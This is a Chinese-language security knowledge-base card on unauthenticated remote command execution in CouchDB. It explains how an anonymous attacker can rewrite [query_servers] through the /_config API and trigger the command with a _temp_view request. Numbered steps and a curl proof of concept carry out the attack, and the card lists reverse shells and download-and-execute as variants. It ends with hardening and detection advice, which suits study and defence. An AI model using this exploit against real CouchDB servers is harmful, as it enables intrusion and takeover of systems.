---
id: web-generic-couchdb-unauth-config-query-servers-temp-view-rce
title: CouchDB 未授权访问 5984：PUT /_config/query_servers/<name> 注册外部命令，_temp_view 指定 language 触发查询服务器执行任意系统命令
type: scenario
domain: web
path: web/generic
technique: couchdb-unauth-config-query-servers-temp-view-rce
tags:
- couchdb
- unauth
- rce
- config-api
- query-servers
- temp-view
- 5984
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1543
  verified_at: '2026-12-22T17:09:38+08:00'
  notes: 已对照原文核对：query_servers 配置机制、/_config 配置 API、三步 PoC（PUT _config/query_servers/cmd 建库插文档 POST _temp_view 触发）与原文一致，示例 IP 已替换为占位；原文3张外链图未随文下载，命令执行成功为原文自述；dedup 与 CVE-2017-12635/12636 卡同 sink 但本卡为未授权直写配置并给出 _temp_view 触发、对方需 CVE 提权或管理员凭据，边界成立，保留。
url: /docs/web/generic/web-generic-couchdb-unauth-config-query-servers-temp-view-rce/
draft: false
kb_aliases:
- CouchDB 未授权 RCE
- CouchDB query_servers 命令执行
- CouchDB _config 配置 API 未授权
- CouchDB _temp_view 触发
- 5984 未授权命令执行
- CouchDB 配置 API 改 query_server
---

## 一句话结论

CouchDB 默认在 5984 端口开放 RESTful API，未配置管理员（未授权访问）时可直接调 `/_config` 配置 API 改写 `[query_servers]`：把某个 language 对应的「查询服务器」程序改成任意系统命令，再向临时视图接口 `/_temp_view` 提交 `{"language":"<name>","map":""}` 让 CouchDB 拉起该查询服务器进程，即可在服务账户权限下执行任意系统命令（原文 PoC 用 `ifconfig >/tmp/6666` 写文件验证）。

## 原理

- **Query Server 机制**：CouchDB 把设计文档函数（map/reduce 等）的计算委托给外部 query server——一个通过标准输入/输出与 CouchDB 通信、使用简单行式 JSON 协议的独立 OS 进程。配置写在 `local.ini` 的 `[query_servers]` 段，格式为 `LANGUAGE = PATH ARGS`；默认已有 `javascript = /usr/bin/couchjs /usr/share/couchdb/server/main.js`、`coffeescript = /usr/bin/couchjs /usr/share/couchdb/server/main-coffee.js`。
- **配置 API 可动态改配置**：CouchDB 提供 Server Configuration API（`/_config`），可以在运行中查询和更新配置值并持久化到配置文件——不必改 `local.ini` 重启。
- **为什么能执行命令**：`[query_servers]` 的值会被当作「可执行程序 + 参数」整体拉起为外部进程（Unix 下按 shell 命令解释，故 PoC 里的 `>` 重定向可用）。未授权访问者通过 `PUT /_config/query_servers/<name>` 把该值设成任意命令后，只要让 CouchDB 以该 language 启动一次 query server，命令即被执行。
- **如何触发**：创建一个库并插入一条文档，然后 `POST /<db>/_temp_view` 提交 `{"language":"<name>","map":""}`——临时视图按指定的 `language` 查找 query server 并拉起，于是执行刚写入的命令。
- **前提是未授权**：CouchDB 未配置 `[admins]`、且监听在可达地址（默认 `bind_address = 0.0.0.0`）时，`/_config` 等管理接口匿名可写；原文指出这类未授权访问不仅可造成数据丢失/泄露，还能走到任意系统命令执行。

## 触发条件

- CouchDB 5984（或自定义端口）网络可达，且未设置管理员密码（`[admins]` 为空/匿名可访问 `/_config`），或已有可用管理员凭据。
- 目标未禁用 `/_config` 写接口，`query_servers` 可被修改。
- 能向 CouchDB 发起创建数据库/文档与 `_temp_view` 请求。
- 服务进程权限即命令执行权限（CouchDB 常以服务账户运行）。

## 利用步骤

1. 探测 `http://target:5984/`（或 `/_utils/`）确认 CouchDB 存活且匿名可访问。
2. 新增一个 query server 语言项，值为要执行的命令：`PUT /_config/query_servers/cmd`，请求体为 JSON 字符串，如 `"/sbin/ifconfig >/tmp/6666"`。
3. 新建临时库：`PUT /vultest`。
4. 在库中插入一条文档：`PUT /vultest/vul`，体为 `{"_id":"770895a97726d5ca6d70a22173005c7b"}`。
5. 触发执行：`POST /vultest/_temp_view?limit=11`，`Content-Type: application/json`，体为 `{"language":"cmd","map":""}`。
6. 验证：命令输出落到 `/tmp/6666`（或换成反弹 shell、写文件、下载执行等命令）。

## PoC

```bash
# 1) 新增 query_server 配置，值就是待执行的系统命令（JSON 字符串）
curl -X PUT 'http://target:5984/_config/query_servers/cmd' \
  -d '"/sbin/ifconfig >/tmp/6666"'

# 2) 新建临时库并插入一条记录
curl -X PUT 'http://target:5984/vultest'
curl -X PUT 'http://target:5984/vultest/vul' \
  -d '{"_id":"770895a97726d5ca6d70a22173005c7b"}'

# 3) 调用 query_server 处理数据（_temp_view 指定 language=cmd 触发执行）
curl -X POST 'http://target:5984/vultest/_temp_view?limit=11' \
  -d '{"language":"cmd","map":""}' \
  -H 'Content-Type: application/json'
```

## 变体与关联

- 关联：[[web-generic-rce-couchdb-cve-2017-12635-12636]]——同一 sink（`/_config/query_servers` 写命令后触发）；那张卡是 2017 年 CVE 链，需先用重复 `roles` 键提权出管理员（或已有管理员凭据）才能写配置，本卡是未授权直连 `/_config` 的场景，并给出 `_temp_view` 的具体触发请求。
- 变体：命令可换成反弹 shell、写 cron/authorized_keys、下载并执行等；language 名 `cmd` 可任意命名。
- 变体：若目标设置了弱管理员密码，可带 Basic 认证走同一 `/_config` 接口。
- 边界：已配置 `[admins]` 且强口令、`bind_address` 仅本地、`_config` 被禁用或网络不可达时利用失败。

## 检测与防御

- 修复：在 `/etc/couchdb/local.ini` 把 `bind_address = 0.0.0.0` 改为 `127.0.0.1`；在 `[admins]` 段配置管理员密码；两项均需重启 CouchDB 生效。
- 加固：防火墙/安全组禁止 5984 对公网暴露；定期检查 `[query_servers]` 是否被改写；CouchDB 以最小权限账户运行；限制服务进程出网。
- 检测：`/_config/query_servers` 出现异常 language 或命令值；`/_temp_view` 请求带自定义 `language`；CouchDB 进程拉起 shell/ifconfig 等子进程。
